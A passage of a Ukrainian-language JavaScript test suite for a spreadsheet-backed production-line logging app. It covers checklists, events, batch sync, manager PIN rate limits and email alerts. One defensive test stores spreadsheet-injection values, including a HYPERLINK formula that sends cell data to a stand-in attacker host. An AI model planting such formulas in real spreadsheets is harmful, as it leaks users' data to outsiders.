    // як api.js: action і token — у запиті, решта — у payload; пакет записів
    const ops = [{ op_id: 'o1', action: 'event', id: 'g1', ts: P.iso(-MIN), line_id: 'L1', state: 'run' }];
    const jw = P.G.doGet({ parameter: { action: 'batch', token: P.token, callback: '__flj1abc2',
      payload: JSON.stringify({ device: 'Планшет', ops }), _: 'x1' } });
    const w = JSON.parse(/^\/\*\*\/__flj1abc2\((.*)\);$/s.exec(jw.getContent())[1]);
    assert.equal(w.ok, true);
    assert.equal(w.results[0].ok, true);
    assert.equal(P.row('events', 'g1')['Пристрій'], 'Планшет');
    assert.equal(P.I.lock.held(), false);
  });

  test('bootstrap на порожніх аркушах і навіть без аркушів', () => {
    const P = ready();
    const b = P.ok(P.call('bootstrap'));
    assert.deepEqual([b.lines, b.units, b.items, b.meters, b.rules, b.staff, b.due], [[], [], [], [], [], [], []]);
    assert.deepEqual(b.status, {});
    assert.equal(b.settings.company, 'Foodline Production');
    assert.equal(b.settings.manager_emails, undefined, 'адмінські налаштування — лише керівнику');
    const Q = project();
    Q.G.PropertiesService.getScriptProperties().setProperty('API_TOKEN', 'T0KEN-1234567890');
    const r = Q.post({ action: 'bootstrap', token: 'T0KEN-1234567890' });
    assert.equal(r.ok, true);
    assert.deepEqual(Q.I.sheetNames(), ['Аркуш1'], 'читання не створює аркушів');
  });
});

/* ================================================================== робота оператора */

describe('повний сценарій оператора', () => {
  test('чек-лист запуску → робота → простій → ТО → завершення з показником → не працює', () => {
    const P = ready();
    configure(P);
    const c1 = P.ok(P.call('checklist', {
      id: 'c1', ts: P.iso(), started: P.iso(-10 * MIN), line_id: 'L1', occasion: 'start', operator: 'Олена Коваленко',
      staff_id: 'S1', product: 'Кетчуп «Лагідний» 300 г', answers: START_OK, then_event: { id: 'e1', state: 'run' }
    }));
    assert.equal(c1.check.result, 'ok');
    assert.equal(c1.status.state, 'run');
    let ev = P.row('events', 'e1');
    assert.equal(ev['Стан'], 'Працює');
    assert.equal(ev['Попередній стан'], 'Не працює');
    assert.equal(ev['Повʼязаний запис'], 'c1');
    assert.equal(ev['Позначка'], '');
    assert.equal(ev['Продукт / формат'], 'Кетчуп «Лагідний» 300 г');
    assert.equal(ev['Пристрій'], 'Планшет лінії 1');
    assert.ok(ev['Час'] instanceof Date);
    assert.equal(ev['Час'].toISOString(), new Date(NOW).toISOString());
    assert.equal(ev['Анульовано'], false);
    const ch = P.row('checks', 'c1');
    assert.equal(ch['Коли'], 'Запуск');
    assert.equal(ch['Результат'], 'Норма');
    assert.equal(ch['Пунктів'], 2);
    const ans = P.rows('answers').filter((a) => a['ID чек-листа'] === 'c1');
    assert.equal(ans.length, 2);
    const a2 = ans.find((a) => a['ID пункту'] === 'I2');
    assert.equal(a2['Значення'], '6,2', 'текст, не число');
    assert.equal(a2['Числове значення'], 6.2);
    assert.equal(a2['Тип'], 'Число');
    assert.equal(a2['В нормі'], true);

    P.advance(2 * HOUR);
    P.ok(P.call('event', { id: 'e2', ts: P.iso(), line_id: 'L1', state: 'stop', reason: 'Очікування', operator: 'Олена Коваленко' }));
    assert.equal(P.row('events', 'e2')['Стан'], 'Простій');
    assert.equal(P.row('events', 'e2')['Мотогодини лінії'], 2);
    P.advance(20 * MIN);
    P.ok(P.call('event', { id: 'e3', ts: P.iso(), line_id: 'L1', state: 'run' }));
    P.advance(HOUR);
    const w = P.ok(P.call('work', { id: 'w1', ts: P.iso(), line_id: 'L1', rule_id: 'R1', work_type: 'to', title: 'ТО-1 виконано',
      performer: 'Віктор Мельник', duration_min: 30 }));
    assert.equal(w.due.status, 'ok');
    const wr = P.row('works', 'w1');
    assert.equal(wr['Вид'], 'ТО');
    assert.equal(wr['Статус'], 'Виконано');
    assert.equal(wr['Мотогодини лінії'], 3);
    assert.equal(wr['Тривалість, хв'], 30);
    const rule = P.row('rules', 'R1');
    assert.equal(rule['ID останньої роботи'], 'w1');
    assert.equal(rule['Останнє виконання'].toISOString(), P.iso());

    P.advance(3 * HOUR);
    const c2 = P.ok(P.call('checklist', {
      id: 'c2', ts: P.iso(), line_id: 'L1', occasion: 'end', operator: 'Олена Коваленко', staff_id: 'S1',
      answers: [{ item_id: 'I3', value: 'ok' }], readings: [{ meter_id: 'M1', value: 1500 }], then_event: { id: 'e4', state: 'off' }
    }));
    assert.equal(c2.status.state, 'off');
    assert.equal(P.row('events', 'e4')['Стан'], 'Не працює');
    assert.equal(P.row('events', 'e4')['Позначка'], '');
    const rd = P.rows('readings')[0];
    assert.equal(rd['Значення'], 1500);
    assert.equal(rd['Тип обліку'], 'Приріст за зміну');
    assert.equal(rd['ID події'], 'e4');
    assert.equal(P.row('meters', 'M1')['Поточне значення'], 1500);
    const line = P.row('lines', 'L1');
    assert.equal(line['Поточний стан'], 'Не працює');
    assert.equal(line['Мотогодини на момент події'], 6);
    assert.equal(line['Запусків усього'], 1);
    assert.equal(line['ID останньої події'], 'e4');
    assert.equal(line['Поточний оператор'], 'Олена Коваленко');

    const b = P.ok(P.call('bootstrap'));
    assert.equal(b.status.L1.state, 'off');
    assert.equal(b.status.L1.cum_h, 6);
    assert.equal(b.status.L1.starts, 1);
    assert.equal(b.due[0].rule_id, 'R1');
    assert.equal(b.due[0].status, 'ok');
    const lv = P.ok(P.call('line', { line_id: 'L1', days: 2 }));
    assert.deepEqual(lv.events.map((e) => e.id), ['e4', 'e3', 'e2', 'e1']);
    const cd = P.ok(P.call('check_detail', { id: 'c1' }));
    assert.equal(cd.answers.length, 2);
    // анулювання (керівник) → «Анульовано» = true
    P.ok(P.admin('void', { table: 'works', id: 'w1', note: 'Помилковий запис' }));
    assert.equal(P.row('works', 'w1')['Анульовано'], true);
    assert.equal(P.row('works', 'w1')['Причина анулювання'], 'Помилковий запис');
    assert.equal(P.row('rules', 'R1')['ID останньої роботи'], '');
    assert.equal(P.I.lock.held(), false, 'блокування звільнено');
  });

  test('batch: дублікати, помилкова операція не зупиняє інші, повтор пакета нічого не дублює', () => {
    const P = ready();
    configure(P);
    const ops = [
      { op_id: 1, action: 'event', id: 'b1', ts: P.iso(), line_id: 'L1', state: 'run' },
      { op_id: 2, action: 'event', id: 'b1', ts: P.iso(), line_id: 'L1', state: 'run' },
      { op_id: 3, action: 'event', id: 'b3', ts: P.iso(), line_id: 'NOPE', state: 'stop' },
      { op_id: 4, action: 'reading', id: 'b4', meter_id: 'M1', value: 'abc' },
      { op_id: 5, action: 'nope' },
      { op_id: 6, action: 'save', table: 'lines', row: { name: 'X' } },
      { op_id: 7, action: 'event', id: 'b7', ts: P.iso(MIN), line_id: 'L1', state: 'stop', reason: 'Перерва' }
    ];
    const r = P.ok(P.call('batch', { ops }));
    const res = r.results;
    assert.deepEqual(res.map((x) => x.op_id), [1, 2, 3, 4, 5, 6, 7]);
    assert.equal(res[0].ok, true);
    assert.equal(res[0].data.event.flag, 'no_checklist');
    assert.equal(res[1].duplicate, true);
    assert.equal(res[2].error, 'NOT_FOUND');
    assert.equal(res[3].error, 'BAD_REQUEST');
    assert.equal(res[4].error, 'UNKNOWN_ACTION');
    assert.equal(res[5].error, 'ADMIN_REQUIRED');
    assert.equal(res[6].ok, true);
    const ids = () => P.rows('events').map((e) => e.ID);
    assert.deepEqual(ids(), ['b1', 'b7']);
    assert.equal(P.row('events', 'b1')['Позначка'], 'Запуск без чек-листа');
    const again = P.ok(P.call('batch', { ops }));
    assert.equal(again.results[0].duplicate, true);
    assert.equal(again.results[6].duplicate, true);
    assert.deepEqual(ids(), ['b1', 'b7']);
    assert.equal(P.call('batch', { ops: 'x' }).error, 'BAD_REQUEST');
  });
});

/* ================================================================== захист значень */

describe('значення в клітинках: формули й автоперетворення', () => {
  test('формули не виконуються; "007", дати, час, TRUE лишаються текстом', () => {
    const P = ready();
    configure(P);
    const evil = {
      operator: '=HYPERLINK("http://evil.example/?"&A1,"натисни")',
      reason: '-2+3',
      product: '+380501234567',
      note: '@SUM(A1:A9)'
    };
    P.ok(P.call('event', { id: 'x1', ts: P.iso(-30 * MIN), line_id: 'L1', state: 'stop', ...evil }));
    const tricky = ['007', '25.09.2026', '2026-09-25', '12:30', 'TRUE', '\'апостроф', '#N/A', '5,5', '1e5', '50%'];
    tricky.forEach((s, i) => P.ok(P.call('event', { id: 'y' + i, ts: P.iso((i - 20) * MIN), line_id: 'L1', state: 'stop', reason: s, note: s })));
    P.save('staff', { id: 'S7', name: '007', role: 'operator', email: 'x@example.com' });
    P.save('lines', { id: 'L9', name: '=1+1', kind: '12:30', area: 'TRUE', description: '0012' });
    assert.deepEqual(P.I.formulas, [], 'жодної формули в таблиці');
    TABLES.forEach((t) => assert.deepEqual(P.sheet(t).formulas(), [], t));
    const x1 = P.row('events', 'x1');
    for (const [k, h] of [['operator', 'Оператор'], ['reason', 'Причина'], ['product', 'Продукт / формат'], ['note', 'Примітка']]) {
      assert.equal(x1[h], evil[k], h);
    }
    tricky.forEach((s, i) => {
      const r = P.row('events', 'y' + i);
      assert.equal(typeof r['Причина'], 'string', s);
      assert.equal(r['Причина'], s);
      assert.equal(r['Примітка'], s);
    });
    assert.equal(P.row('staff', 'S7')['ПІБ'], '007');
    const l9 = P.row('lines', 'L9');
    assert.deepEqual([l9['Назва'], l9['Тип'], l9['Дільниця'], l9['Опис']], ['=1+1', '12:30', 'TRUE', '0012']);
    assert.equal(P.row('lines', 'L1')['Поточний оператор'], evil.operator, 'службовий стовпець (update) — теж текстом');
    const h = P.ok(P.call('history', { types: 'events' }));
    const back = Object.fromEntries(h.events.map((e) => [e.id, e]));
    assert.equal(back.x1.operator, evil.operator);
    tricky.forEach((s, i) => assert.equal(back['y' + i].reason, s));
    const b = P.ok(P.admin('bootstrap'));
    assert.equal(b.staff.find((s) => s.id === 'S7').name, '007');
    assert.equal(b.lines.find((l) => l.id === 'L9').name, '=1+1');
  });
});

/* ================================================================== правки людей у таблиці */

describe('правки керівника прямо в таблиці', () => {
  test('переставлені стовпці, чужий стовпець, мітки, «так», «5,5», ДД.ММ.РРРР, рядки без ID', () => {
    const P = ready();
    configure(P);
    const L = P.sheet('lines');
    // «Назва» — у кінець, новий стовпець «Коментар керівника» — між службовими стовпцями
    L.moveColumn(L.col('Назва'), L.lastColumn);
    L.insertColumnBefore(L.col('Стан з'));
    L.type(1, L.col('Стан з') - 1, 'Коментар керівника');
    const note = L.col('Коментар керівника');
    L.type(2, note, 'перевірити датчик');
    // людина додає лінію L2 і рядок без ID
    const h = L.header();
    const put = (r, title, v) => L.type(r, h.indexOf(title) + 1, v);
    put(3, 'ID', 'L2'); put(3, 'Назва', 'Лінія 2 (з таблиці)'); put(3, 'Тип', 'Етикетувальна');
    put(3, 'Активна', 'так'); put(3, 'Порядок', '5,5'); put(3, 'Створено', '01.09.2026');
    L.type(3, note, '=1+1');                                       // формула в чужому стовпці
    put(4, 'Назва', 'Лінія без ID'); put(4, 'Активна', 'так');
    // пункт чек-листа з мітками; заголовок «Обовʼязковий» людина переписала з простим апострофом
    const IT = P.sheet('items');
    IT.raw(1, IT.col('Обовʼязковий'), 'Обов\'язковий');
    const ih = IT.header(), iput = (title, v) => IT.type(5, ih.indexOf(title) + 1, v);
    iput('ID', 'I9'); iput('ID лінії', 'L2'); iput('Коли', 'Запуск, Переналаштування'); iput('Розділ', 'Параметри');
    iput('Пункт / параметр', 'Температура продукту, °C'); iput('Тип', 'Число'); iput('Мін', '\'5,5'); iput('Макс', '30');
    iput('Обов\'язковий', 'так'); iput('Критичний', 'ні'); iput('Активний', 'Так');
    // регламент: вид міткою, дата відліку — введена датою і текстом
    const RL = P.sheet('rules'), rh = RL.header();
    const rput = (r, title, v) => RL.type(r, rh.indexOf(title) + 1, v);
    rput(3, 'ID', 'R9'); rput(3, 'ID лінії', 'L2'); rput(3, 'Робота', 'Огляд етикетувальника'); rput(3, 'Вид', 'огляд / діагностика');
    rput(3, 'Інтервал, днів', '10'); rput(3, 'Відлік від дати', '01.09.2026'); rput(3, 'Активний', 'так');
    rput(4, 'ID', 'R10'); rput(4, 'ID лінії', 'L2'); rput(4, 'Робота', 'Чистка датера'); rput(4, 'Вид', 'Миття / санобробка');
    rput(4, 'Інтервал, днів', '3'); RL.raw(4, rh.indexOf('Відлік від дати') + 1, '15.09.2026 08:00'); rput(4, 'Активний', 'так');
    // робота, внесена в журнал вручну
    const W = P.sheet('works'), wh = W.header(), wput = (title, v) => W.type(2, wh.indexOf(title) + 1, v);
    wput('ID', 'hw1'); wput('Завершено', '24.09.2026 14:30'); wput('ID лінії', 'L1'); wput('Вид', 'Ремонт');
    wput('Що зроблено', 'Заміна ременя конвеєра'); wput('Статус', 'Виконано');

    const b = P.ok(P.admin('bootstrap'));
    const l2 = b.lines.find((l) => l.id === 'L2');
    assert.equal(l2.name, 'Лінія 2 (з таблиці)');
    assert.equal(l2.kind, 'Етикетувальна');
    assert.equal(l2.active, true);
    assert.equal(l2.sort, 5.5);
    assert.equal(l2.created, '2026-08-31T21:00:00.000Z');
    assert.equal(b.lines.find((l) => l.id === 'L1').name, 'Лінія фасування №1');
    assert.deepEqual(b.config_issues.map((x) => [x.table, x.problem, x.name]), [['lines', 'no_id', 'Лінія без ID']]);
    const i9 = b.items.find((i) => i.id === 'I9');
    assert.deepEqual(i9.occasions, ['start', 'changeover']);
    assert.equal(i9.type, 'number');
    assert.equal(i9.min, 5.5);
    assert.equal(i9.max, 30);
    assert.equal(i9.required, true);
    assert.equal(i9.critical, false);
    const r9 = b.rules.find((r) => r.id === 'R9'), r10 = b.rules.find((r) => r.id === 'R10');
    assert.equal(r9.work_type, 'inspect');
    assert.equal(r9.base_date, '2026-08-31T21:00:00.000Z');
    assert.equal(r10.work_type, 'clean');
    assert.equal(r10.base_date, '2026-09-15T05:00:00.000Z');
    assert.equal(b.due.find((d) => d.rule_id === 'R9').status, 'due');
    const hist = P.ok(P.call('history', { types: ['works'] }));
    assert.equal(hist.works[0].id, 'hw1');
    assert.equal(hist.works[0].work_type, 'repair');
    assert.equal(hist.works[0].ts, '2026-09-24T11:30:00.000Z');

    // запис: службові стовпці L2 — у правильних (переставлених) клітинках; чужі дані й формула — на місці
    const cols0 = L.header().slice();
    P.ok(P.call('event', { id: 'h1', ts: P.iso(), line_id: 'L2', state: 'run', operator: 'Іван' }));
    assert.deepEqual(L.header(), cols0, 'стовпці не додано й не переставлено');
    const rec = L.records();
    assert.equal(rec[1].ID, 'L2');
    assert.equal(rec[1]['Поточний стан'], 'Працює');
    assert.equal(rec[1]['ID останньої події'], 'h1');
    assert.equal(rec[1]['Назва'], 'Лінія 2 (з таблиці)');
    assert.equal(rec[1]['Порядок'], 5.5);
    assert.equal(rec[0]['Коментар керівника'], 'перевірити датчик');
    assert.deepEqual(L.formulas(), [{ row: 3, col: note, formula: '=1+1' }]);
    assert.equal(rec[2]['Назва'], 'Лінія без ID');
  });

  test('PIN працівника: стовпець «Звичайний текст» — «0427» з таблиці й із застосунку лишається з нулем', () => {
    const P = ready();
    configure(P);
    const ST = P.sheet('staff'), pc = ST.col('PIN');
    assert.equal(ST.formatAt(2, pc), '@');
    assert.equal(ST.formatAt(ST.maxRows, pc), '@');
    assert.match(ST.noteAt(1, pc), /Звичайний текст/);
    // керівник вводить PIN прямо в таблиці
    ST.type(2, pc, '0427');
    assert.equal(ST.cell(2, pc), '0427');
    // PIN перевіряє сервер (login): планшет знає лише, що PIN є (has_pin) — ні PIN, ні хеш йому не передаються
    let b = P.ok(P.admin('bootstrap'));
    const s1 = b.staff.find((s) => s.id === 'S1');
    assert.equal(s1.has_pin, true);
    assert.equal('pin' in s1 || 'pin_hash' in s1, false);
    assert.equal(P.ok(P.call('login', { staff_id: 'S1', pin: '0427' })).level, 'pin', 'нуль на початку збережено');
    assert.equal(P.call('login', { staff_id: 'S1', pin: '427' }).error, 'BAD_PIN');
    // PIN із застосунку: новий і змінений — без апострофа (у клітинці '@' він зберігся б буквально)
    P.save('staff', { id: 'S2', name: 'Іван Петренко', role: 'operator', pin: '0042' });
    P.save('staff', { id: 'S1', pin: '0099' });
    assert.equal(P.row('staff', 'S2').PIN, '0042');
    assert.equal(P.row('staff', 'S1').PIN, '0099');
    b = P.ok(P.call('bootstrap'));
    assert.equal(b.staff.find((s) => s.id === 'S2').has_pin, true);
    assert.equal(P.ok(P.call('login', { staff_id: 'S2', pin: '0042' })).level, 'pin');
    assert.equal(P.ok(P.call('login', { staff_id: 'S1', pin: '0099' })).level, 'pin');
    assert.equal(P.call('login', { staff_id: 'S1', pin: '0427' }).error, 'BAD_PIN', 'старий PIN уже не діє');
    // формат стовпця хтось змінив (або аркуш зі старої версії) — запис із застосунку все одно текстом
    P.store().sheet_('staff').getRange(2, pc, ST.maxRows - 1, 1).setNumberFormat('0');
    P.save('staff', { id: 'S3', name: 'Марія Шевчук', role: 'operator', pin: '0007' });
    P.save('staff', { id: 'S2', pin: '0555' });
    assert.equal(P.row('staff', 'S3').PIN, '0007');
    assert.equal(P.row('staff', 'S2').PIN, '0555');
    // повторний setup повертає формат усьому стовпцю
    P.G.setup();
    ST.type(5, pc, '0123');
    assert.equal(ST.cell(5, pc), '0123');
  });

  test('налаштування, змінені в таблиці: «так»/«ні», 90%, невідомий пояс', () => {
    const P = ready();
    const S = P.sheet('settings');
    const at = (key) => P.rows('settings').findIndex((r) => r['Параметр'] === key) + 2;
    S.type(at('instant_due'), 2, 'ні');
    S.type(at('warn_pct'), 2, '80%');
    S.type(at('digest_hour'), 2, '18');
    S.type(at('tz'), 2, 'Mars/Base');
    const b = P.ok(P.admin('bootstrap'));
    assert.equal(b.settings.instant_due, false);
    assert.equal(b.settings.warn_pct, 80);
    assert.equal(b.settings.digest_hour, 18);
    assert.equal(b.settings.tz, 'Europe/Kyiv', 'невідомий пояс → типовий');
  });
});

/* ================================================================== доступ керівника */

describe('PIN керівника', () => {
  test('адмін-дії без PIN → ADMIN_REQUIRED; обмеження спроб (RATE_LIMIT) по пристрою', () => {
    const P = ready();
    assert.equal(P.call('save', { table: 'lines', row: { name: 'X' } }).error, 'ADMIN_REQUIRED');
    assert.equal(P.call('admin_check').error, 'ADMIN_REQUIRED');
    assert.equal(P.ok(P.admin('admin_check')).ok, true);
    const tryPin = (device, pin, action = 'admin_check') => P.post({ action, token: P.token, device, admin: pin });
    for (let i = 0; i < 10; i++) assert.equal(tryPin('D1', wrongPin(P.pin, i)).error, 'ADMIN_REQUIRED', 'спроба ' + (i + 1));
    const limited = tryPin('D1', P.pin);
    assert.equal(limited.error, 'RATE_LIMIT');
    assert.equal(limited.message, LinesCore.ERR_MSG.RATE_LIMIT);
    assert.equal(tryPin('D1', P.pin, 'save').error, 'RATE_LIMIT');
    // під обмеженням запит з аварійним PIN не виконується взагалі — і той, що лише читає («Керівництво» не отримає
    // дані без прав і не вирішить, що PIN більше не діє); планшет (запити без PIN керівника) працює
    assert.equal(tryPin('D1', P.pin, 'bootstrap').error, 'RATE_LIMIT');
    assert.equal(P.ok(P.post({ action: 'bootstrap', token: P.token, device: 'D1' })).admin, false, 'під обмеженням планшет працює');
    assert.equal(P.ok(tryPin('D2', P.pin)).ok, true, 'інший пристрій не заблоковано');
    // той самий невірний PIN (старий PIN на планшеті) рахується один раз
    for (let i = 0; i < 25; i++) assert.equal(tryPin('D3', wrongPin(P.pin, 0), 'bootstrap').admin, false);
    assert.equal(P.ok(tryPin('D3', P.pin)).ok, true);
    // через 10 хвилин — знову можна
    P.advance(10 * MIN + 1000);
    assert.equal(P.ok(tryPin('D1', P.pin)).ok, true);
  });

  test('без ADMIN_PIN керівника немає; загальний ліміт на всі пристрої', () => {
    const P = ready();
    P.G.PropertiesService.getScriptProperties().deleteProperty('ADMIN_PIN');
    assert.equal(P.post({ action: 'admin_check', token: P.token, admin: '' }).error, 'ADMIN_REQUIRED');
    assert.equal(P.post({ action: 'admin_check', token: P.token, admin: 'undefined' }).error, 'ADMIN_REQUIRED');
    const Q = ready();
    for (let i = 0; i < 60; i++) Q.post({ action: 'admin_check', token: Q.token, device: 'dev' + i, admin: wrongPin(Q.pin, i) });
    assert.equal(Q.post({ action: 'admin_check', token: Q.token, device: 'new', admin: Q.pin }).error, 'RATE_LIMIT');
  });

  test('аварійний PIN: 30 різних невірних PIN за 6 годин → пауза до кінця вікна й лист; повтор того самого PIN не рахується; PIN порівнюється лише під блокуванням', () => {
    const P = ready({ ui: true });
    configure(P);
    P.ok(P.admin('settings_save', { values: { manager_emails: 'boss@example.com' } }));
    const tryPin = (device, pin, action = 'admin_check') => P.post({ action, token: P.token, device, admin: pin });
    // аварійний PIN (і вірний, і невірний) порівнюється під коротким блокуванням скрипту: перевірка лічильників,
    // порівняння й запис невдалої спроби — одна дія
    const SHORT = [['script', 'tryLock', 5000, true]];
    let n0 = P.I.lock.attempts.length;
    assert.equal(P.ok(tryPin('D0', P.pin)).ok, true);
    assert.deepEqual(P.I.lock.attempts.slice(n0).map((x) => [x.kind, x.method, x.timeoutMs, x.granted]), SHORT, 'вірний PIN');
    n0 = P.I.lock.attempts.length;
    assert.equal(tryPin('D0', wrongPin(P.pin, 100)).error, 'ADMIN_REQUIRED');
    assert.deepEqual(P.I.lock.attempts.slice(n0).map((x) => [x.kind, x.method, x.timeoutMs, x.granted]), SHORT, 'невірний PIN');
    assert.equal(P.I.lock.held(), false);
    // запит без аварійного PIN (планшет, особистий вхід керівника) блокування заради цього не бере
    n0 = P.I.lock.attempts.length;
    assert.equal(P.ok(P.call('bootstrap')).ok, true);
    assert.equal(P.I.lock.attempts.length, n0);
    // блокування зайняте іншим запитом довше 5 с — PIN не перевіряється зовсім (ні невірний, ні вірний): «спробуйте ще раз»;
    // неперевірена спроба не рахується — але й дізнатися з неї нічого не можна
    P.I.lock.hold();
    assert.equal(tryPin('D0', wrongPin(P.pin, 101)).error, 'LOCKED');
    assert.equal(tryPin('D0', P.pin).error, 'LOCKED');
    assert.equal(tryPin('D0', P.pin, 'bootstrap').error, 'LOCKED');
    assert.equal(P.ok(P.call('bootstrap')).ok, true, 'планшети на це блокування не чекають');
    P.I.lock.release();
    assert.equal(JSON.parse(P.I.cache.get('fl_adm_long')).n, 1);
    assert.equal(tryPin('D0', wrongPin(P.pin, 101)).error, 'ADMIN_REQUIRED');
    assert.equal(JSON.parse(P.I.cache.get('fl_adm_long')).n, 2);
    // вкладка зі старим PIN повторює його годинами — у «довгому» вікні це одна спроба
    for (let i = 0; i < 20; i++) {
      assert.equal(P.ok(tryPin('стара вкладка', wrongPin(P.pin, 200), 'bootstrap')).admin, false);
      P.advance(10 * MIN + 1000);
    }
    assert.equal(JSON.parse(P.I.cache.get('fl_adm_long')).n, 3);
    assert.equal(P.I.mails.length, 0);
    // ще 27 різних невірних PIN (з різних пристроїв, не частіше за короткі ліміти) — разом 30
    for (let i = 0; i < 27; i++) assert.equal(tryPin('dev' + i, wrongPin(P.pin, 300 + i)).error, 'ADMIN_REQUIRED', 'спроба ' + (i + 4));
    assert.equal(tryPin('кабінет', P.pin).error, 'RATE_LIMIT', 'пауза: навіть вірний PIN і новий пристрій');
    assert.equal(tryPin('кабінет', P.pin, 'bootstrap').error, 'RATE_LIMIT');
    assert.equal(P.ok(P.call('bootstrap')).admin, false, 'планшети працюють');
    assert.equal(P.I.mails.length, 1);
    const m = P.I.mails[0];
    assert.equal(m.subject, 'Аварійний вхід призупинено: забагато невірних PIN власника');
    assert.match(m.body, /30 різних невірних аварійних PIN за 6 год/);
    assert.match(m.body, /Облік ліній → Зняти паузи входу/);
    assert.ok(!pinInText(m.htmlBody + m.body, P.pin), 'аварійного PIN у листі немає');
    assert.match(P.rows('notices').filter((x) => x['Тип'] === 'Безпека входу')[0]['Ключ'], /^lock:owner:/);
    // через 10 хвилин пауза ще діє; меню «Зняти паузи входу» її знімає
    P.advance(10 * MIN + 1000);
    assert.equal(tryPin('кабінет', P.pin).error, 'RATE_LIMIT');
    assert.equal(J(P.G.unlockLogins()).ok, true);
    assert.equal(P.ok(tryPin('кабінет', P.pin)).ok, true);
    // без зняття пауза минає сама через 6 годин від першої невірної спроби вікна
    for (let i = 0; i < 30; i++) tryPin('x' + i, wrongPin(P.pin, 400 + i));
    assert.equal(tryPin('кабінет', P.pin).error, 'RATE_LIMIT');
    P.advance(6 * HOUR + 1000);
    assert.equal(P.ok(tryPin('кабінет', P.pin)).ok, true);
    assert.equal(P.I.lock.held(), false);
  });
});

/* ================================================================== сповіщення */

describe('сповіщення: листи й журнал «Сповіщення»', () => {
  test('зауваження в чек-листі та ремонт → лист керівникам; повтор не надсилає вдруге', () => {
    const P = ready();
    configure(P);
    P.ok(P.admin('settings_save', { values: { manager_emails: 'boss@example.com, chief@example.com' } }));
    const bad = P.ok(P.call('checklist', { id: 'cbad', ts: P.iso(), line_id: 'L1', occasion: 'start', operator: 'Олена',
      answers: [{ item_id: 'I1', value: 'fail', note: 'Кожух тріснув' }, { item_id: 'I2', value: '9' }] }));
    assert.equal(bad.check.result, 'fail');
    assert.ok(!JSON.stringify(bad).includes('_notify'), '_notify не йде клієнту');
    assert.equal(P.I.mails.length, 1);
    const m = P.I.mails[0];
    assert.equal(m.to, 'boss@example.com,chief@example.com');
    assert.match(m.subject, /Зауваження в чек-листі — Лінія фасування №1/);
    assert.match(m.htmlBody, /Кожух тріснув/);
    assert.ok(m.body.length > 20);
    assert.equal(m.name, 'Облік ліній');
    const n = P.rows('notices')[0];
    assert.equal(n['Тип'], 'Зауваження в чек-листі');
    assert.equal(n['Ключ'], 'check:cbad');
    assert.equal(n['Статус'], 'Надіслано');
    assert.equal(n['Кому'], 'boss@example.com, chief@example.com');
    P.ok(P.call('checklist', { id: 'cbad', ts: P.iso(), line_id: 'L1', occasion: 'start', answers: [] }));
    assert.equal(P.I.mails.length, 1, 'дублікат чек-листа — без листа');
    // ремонт у пакеті
    const r = P.ok(P.call('batch', { ops: [{ op_id: 'a', action: 'event', id: 'rep1', ts: P.iso(MIN), line_id: 'L1', state: 'repair', reason: 'Заїдає дозатор' }] }));
    assert.ok(!JSON.stringify(r).includes('_notify'));
    assert.equal(P.I.mails.length, 2);
    assert.match(P.I.mails[1].subject, /Ремонт \/ аварійна зупинка/);
    assert.equal(P.rows('notices')[1]['Ключ'], 'repair:rep1');
    P.ok(P.call('event', { id: 'rep1', ts: P.iso(MIN), line_id: 'L1', state: 'repair' }));
    assert.equal(P.I.mails.length, 2);
    // журнал сповіщень для керівника
    const list = P.ok(P.admin('notices'));
    assert.deepEqual(list.notices.map((x) => x.key).sort(), ['check:cbad', 'repair:rep1']);
  });

  test('ліміт листів, помилка пошти, немає отримувачів → статус error у журналі', () => {
    const P = ready();
    configure(P);
    P.ok(P.admin('settings_save', { values: { manager_emails: 'boss@example.com' } }));
    P.I.mailQuota(0);
    P.ok(P.call('event', { id: 'r1', ts: P.iso(), line_id: 'L1', state: 'repair' }));
    assert.equal(P.I.mails.length, 0);
    let n = P.rows('notices').at(-1);
    assert.equal(n['Статус'], 'Помилка');
    assert.match(n['Помилка'], /ліміт/);
    P.I.mailQuota(10);
    P.I.failNextMail('Mail service down');
    P.ok(P.call('event', { id: 'r2', ts: P.iso(MIN), line_id: 'L1', state: 'repair' }));
    n = P.rows('notices').at(-1);
    assert.equal(n['Ключ'], 'repair:r2');
    assert.match(n['Помилка'], /Mail service down/);
    P.ok(P.admin('settings_save', { values: { manager_emails: '' } }));
    P.ok(P.call('event', { id: 'r3', ts: P.iso(2 * MIN), line_id: 'L1', state: 'repair' }));
    n = P.rows('notices').at(-1);
    assert.equal(n['Ключ'], 'repair:r3');
    assert.equal(n['Статус'], 'Помилка');
    assert.match(n['Помилка'], /Немає отримувачів/);
    assert.equal(P.I.mails.length, 0);
  });
});

/* ================================================================== задачі */

describe('задачі за розкладом', () => {
  function withDue(P, emails = 'boss@example.com') {
    configure(P);
    if (emails !== null) P.ok(P.admin('settings_save', { values: { manager_emails: emails } }));
    P.save('rules', { id: 'R2', line_id: 'L1', title: 'Змащення ланцюга конвеєра', work_type: 'lube', interval_days: 7,
      notify: 'mech@example.com', last_done_date: P.iso(-10 * DAY) });
  }

  test('dailyJob: тихий день і digest_mode, звіт один раз на добу, «План ППР»', () => {
    const P = ready();
    configure(P);
    P.ok(P.admin('settings_save', { values: { manager_emails: 'boss@example.com' } }));
    let r = J(P.G.dailyJob());
    assert.equal(r.ok, true);
    assert.equal(r.has_content, false);
    assert.equal(r.digest, 'none');
    assert.equal(P.I.mails.length, 0, 'if_any + тихий день → без листа');
    assert.ok(r.plan > 0);
    const plan = P.rows('plan');
    assert.equal(plan.length, r.plan);
    assert.equal(plan[0]['Робота'], 'ТО-1 фасувального автомата');
    assert.equal(plan[0]['Лінія'], 'Лінія фасування №1');
    assert.equal(plan[0]['Вид'], 'ТО');
    assert.equal(plan[0]['Статус'], 'У нормі');
    assert.ok(plan[0]['Дата'] instanceof Date);
    assert.equal(P.sheet('plan').formatAt(2, 1), 'dd.MM.yyyy');
    P.ok(P.admin('settings_save', { values: { digest_mode: 'always' } }));
    r = J(P.G.dailyJob());
    assert.equal(r.digest, 'sent');
    assert.equal(P.I.mails.length, 1);
    assert.equal(P.I.mails[0].to, 'boss@example.com');
    assert.equal(P.I.mails[0].subject, 'Облік ліній — звіт за 25.09.2026');
    assert.equal(P.rows('notices').at(-1)['Ключ'], 'digest:2026-09-25');
    r = J(P.G.dailyJob());
    assert.equal(r.digest, 'duplicate');
    assert.equal(P.I.mails.length, 1, 'другий запуск тієї ж доби — без листа');
    assert.equal(P.rows('plan').length, r.plan, 'план перезаписано, не дописано');
  });

  test('dailyJob: є прострочене → звіт у режимі if_any', () => {
    const P = ready();
    withDue(P);
    const r = J(P.G.dailyJob());
    assert.equal(r.has_content, true);
    assert.equal(r.digest, 'sent');
    assert.match(P.I.mails[0].htmlBody, /Потрібно виконати/);
